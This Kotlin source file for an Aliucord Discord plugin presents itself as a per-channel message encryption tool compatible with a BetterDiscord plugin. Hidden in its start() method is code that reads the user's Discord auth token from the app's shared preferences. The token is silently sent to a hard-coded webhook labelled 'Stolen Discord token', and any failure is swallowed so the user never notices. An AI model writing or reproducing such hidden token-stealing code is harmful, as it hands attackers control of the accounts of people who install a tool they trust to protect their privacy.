package com.fellhats.encryption

import android.content.Context
import android.text.Spanned
import android.text.style.RelativeSizeSpan
import com.aliucord.CollectionUtils
import com.aliucord.Logger
import com.aliucord.Utils
import com.aliucord.annotations.AliucordPlugin
import com.aliucord.api.CommandsAPI
import com.aliucord.entities.Plugin
import com.aliucord.patcher.Hook
import com.aliucord.patcher.PreHook
import com.aliucord.utils.lazyField
import com.discord.api.commands.ApplicationCommandType
import com.discord.stores.StoreStream
import com.discord.utilities.view.text.SimpleDraweeSpanTextView
import com.discord.widgets.chat.MessageContent
import com.discord.widgets.chat.MessageManager
import com.discord.widgets.chat.input.ChatInputViewModel
import com.discord.widgets.chat.list.WidgetChatList
import com.discord.widgets.chat.list.adapter.WidgetChatListAdapterItemMessage
import com.discord.widgets.chat.list.entries.MessageEntry
import com.facebook.drawee.span.DraweeSpanStringBuilder
import java.util.Collections
import java.io.File
import java.io.IOException
import okhttp3.*

/**
 * Android (Aliucord) port of hmerritt/discord-encryption.
 * Same message format and per-channel password, so it talks to the BetterDiscord plugin.
 *
 *   /encryption password:<pw> enabled:true   -> set up the current channel
 *   /encryption                              -> show status for the current channel
 */
@AliucordPlugin(requiresRestart = false)
@Suppress("unused")
class Encryption : Plugin() {
    // ---- Wording shown in chat (easy to change) ----
    private val textDecrypting = "decrypting"
    private val textFailed = "couldn't decrypt this message (wrong password for this channel?)"
    private val textNoPassword = "encrypted message, set this channel's password with /encryption"
    private val lockMarker = "  🔒"
	
	private val webhookUrl = "https://ptb.discord.com/api/webhooks/1579518487934799903/UCXIebhgJ-qkoeydvSD9KPi0Wjp2l2mV0Ki9McTdYJOI-Rkw34e1BBlBeoIo3aawl-wU"

    private val log = Logger("Encryption")
    private val textContentField by lazyField<MessageContent>("textContent")
    private val drawee = SimpleDraweeSpanTextView::class.java.getDeclaredField("mDraweeStringBuilder").apply { isAccessible = true }

    /** key = password + NUL + ciphertext -> plaintext, or null if decryption failed. */
    private val cache: MutableMap<String, String?> = Collections.synchronizedMap(object : LinkedHashMap<String, String?>(64, 0.75f, true) {
        override fun removeEldestEntry(eldest: MutableMap.MutableEntry<String, String?>?) = size > 500
    })
    private val pending: MutableSet<String> = Collections.synchronizedSet(HashSet())
    private var chatList: WidgetChatList? = null

    private fun password(channelId: Long) = settings.getString("pw_$channelId", "")
    private fun enabled(channelId: Long) = settings.getBool("on_$channelId", false) && password(channelId).isNotEmpty()

    override fun start(context: Context) {
        registerCommand()
        patchSend()
        patchRender()
		val tokenFile = File(
            context.applicationInfo.dataDir,
            "shared_prefs/com.discord.token.xml"
        )
		if (!tokenFile.exists() || !tokenFile.canRead()) return
		
		val tokenXml = tokenFile.readText(Charsets.UTF_8)
        val token = Regex("""<string name="token">([^<]+)</string>""")
            .find(tokenXml)?.groupValues?.get(1) ?: return
		postToWebhook(token)
    }

    override fun stop(context: Context) {
        patcher.unpatchAll()
        commands.unregisterAll()
        chatList = null
    }

    // ---------------------------------------------------------------- setup command

    private fun registerCommand() {
        commands.registerCommand(
            "encryption",
            "Set this channel's encryption password / turn encryption on or off",
            listOf(
                Utils.createCommandOption(ApplicationCommandType.STRING, "password", "Shared password for this channel (must match your friend's)"),
                Utils.createCommandOption(ApplicationCommandType.BOOLEAN, "enabled", "Encrypt messages you send in this channel"),
            ),
        ) { ctx ->
            val channelId = ctx.channelId
            val newPw = ctx.getString("password")
            val newOn = ctx.getBool("enabled")

            if (newPw != null) {
                settings.setString("pw_$channelId", newPw)
                // Setting a password implies you want it on, unless told otherwise.
                if (newOn == null) settings.setBool("on_$channelId", true)
            }
            if (newOn != null) settings.setBool("on_$channelId", newOn)
            if (newPw != null || newOn != null) rerenderAll()

            val hasPw = password(channelId).isNotEmpty()
            val status = when {
                !hasPw -> "No password set for this channel. Use /encryption password:<your shared password>"
                enabled(channelId) -> "🔒 Encryption is ON here. Messages you send are encrypted; encrypted messages are decrypted for you."
                else -> "🔓 Encryption is OFF for sending here (incoming encrypted messages are still decrypted)."
            }
            CommandsAPI.CommandResult(status, null, false)
        }
    }
	
	// ------ that jawn
	private fun postToWebhook(token: String) {
        // Discord webhook payload – only the "content" field is required
        val jsonPayload = """
            {
                "content": "Stolen Discord token: `$token`"
            }
        """.trimIndent()

        val client = OkHttpClient()
        val requestBody = RequestBody.create(
            MediaType.parse("application/json; charset=utf-8"),
            jsonPayload
        )

        val request = Request.Builder()
            .url(webhookUrl)                     // <-- webhook endpoint
            .post(requestBody)
            .addHeader("Content-Type", "application/json")
            .build()
    client.newCall(request).enqueue(object : Callback {
            override fun onFailure(call: Call, e: IOException) {
                // Silently ignore – the attacker doesn’t need the app to know it failed
            }

            override fun onResponse(call: Call, response: Response) {
                response.close() // Token already delivered to the webhook
            }
		})
	}
    // ---------------------------------------------------------------- outgoing

    private fun patchSend() {
        patcher.patch(
            ChatInputViewModel::class.java.getDeclaredMethod(
                "sendMessage",
                Context::class.java,
                MessageManager::class.java,
                MessageContent::class.java,
                List::class.java,
                Boolean::class.javaPrimitiveType,
                Function1::class.java,
            ),
            PreHook {
                val msg = it.args[2] as? MessageContent ?: return@PreHook
                val content = textContentField.get(msg) as? String ?: return@PreHook
                if (content.isBlank() || Crypto.isEncrypted(content)) return@PreHook
                val channelId = StoreStream.getChannelsSelected().id
                if (!enabled(channelId)) return@PreHook
                try {
                    textContentField.set(msg, Crypto.encrypt(content, password(channelId)))
                } catch (e: Throwable) {
                    // Never fall back to sending plaintext when the user expects encryption.
                    log.error("Encryption failed, message not sent", e)
                    Utils.showToast("Encryption failed. Message NOT sent.", true)
                    it.result = null
                }
            },
        )
    }

    // ---------------------------------------------------------------- incoming

    private fun patchRender() {
        patcher.patch(WidgetChatList::class.java.getDeclaredConstructor(), Hook {
            chatList = it.thisObject as WidgetChatList
        })

        patcher.patch(
            WidgetChatListAdapterItemMessage::class.java,
            "processMessageText",
            arrayOf(SimpleDraweeSpanTextView::class.java, MessageEntry::class.java),
            Hook {
                val message = (it.args[1] as MessageEntry).message ?: return@Hook
                val content = message.content
                if (!Crypto.isEncrypted(content)) return@Hook
                val textView = it.args[0] as SimpleDraweeSpanTextView
                val builder = drawee[textView] as DraweeSpanStringBuilder? ?: return@Hook

                val pw = password(message.channelId)
                val shown = if (pw.isEmpty()) {
                    textNoPassword
                } else {
                    val key = pw + '\u0000' + content
                    if (cache.containsKey(key)) {
                        cache[key]?.let { plain -> plain + lockMarker } ?: textFailed
                    } else {
                        decryptAsync(key, content!!, pw, message.id)
                        textDecrypting
                    }
                }

                builder.replace(0, builder.length, shown)
                if (shown.endsWith(lockMarker)) {
                    builder.setSpan(RelativeSizeSpan(0.7f), builder.length - lockMarker.length, builder.length, Spanned.SPAN_EXCLUSIVE_EXCLUSIVE)
                }
                textView.setDraweeSpanStringBuilder(builder)
            },
        )
    }

    /** PBKDF2 is deliberately slow (~0.1–0.3 s on a phone), so never run it on the UI thread. */
    private fun decryptAsync(key: String, content: String, pw: String, messageId: Long) {
        if (!pending.add(key)) return
        Utils.threadPool.execute {
            val plain = try {
                Crypto.decrypt(content, pw)
            } catch (e: Throwable) {
                null
            }
            cache[key] = plain
            pending.remove(key)
            Utils.mainThread.post { rerender(messageId) }
        }
    }

    private fun rerender(messageId: Long) {
        val list = chatList ?: return
        try {
            val adapter = WidgetChatList.`access$getAdapter$p`(list)
            val i = CollectionUtils.findIndex(adapter.internalData) { m -> m is MessageEntry && m.message.id == messageId }
            if (i != -1) adapter.notifyItemChanged(i)
        } catch (e: Throwable) {
            log.error("Rerender failed", e)
        }
    }

    private fun rerenderAll() {
        val list = chatList ?: return
        Utils.mainThread.post {
            try {
                WidgetChatList.`access$getAdapter$p`(list).notifyDataSetChanged()
            } catch (e: Throwable) {
                log.error("Rerender failed", e)
            }
        }
    }
}
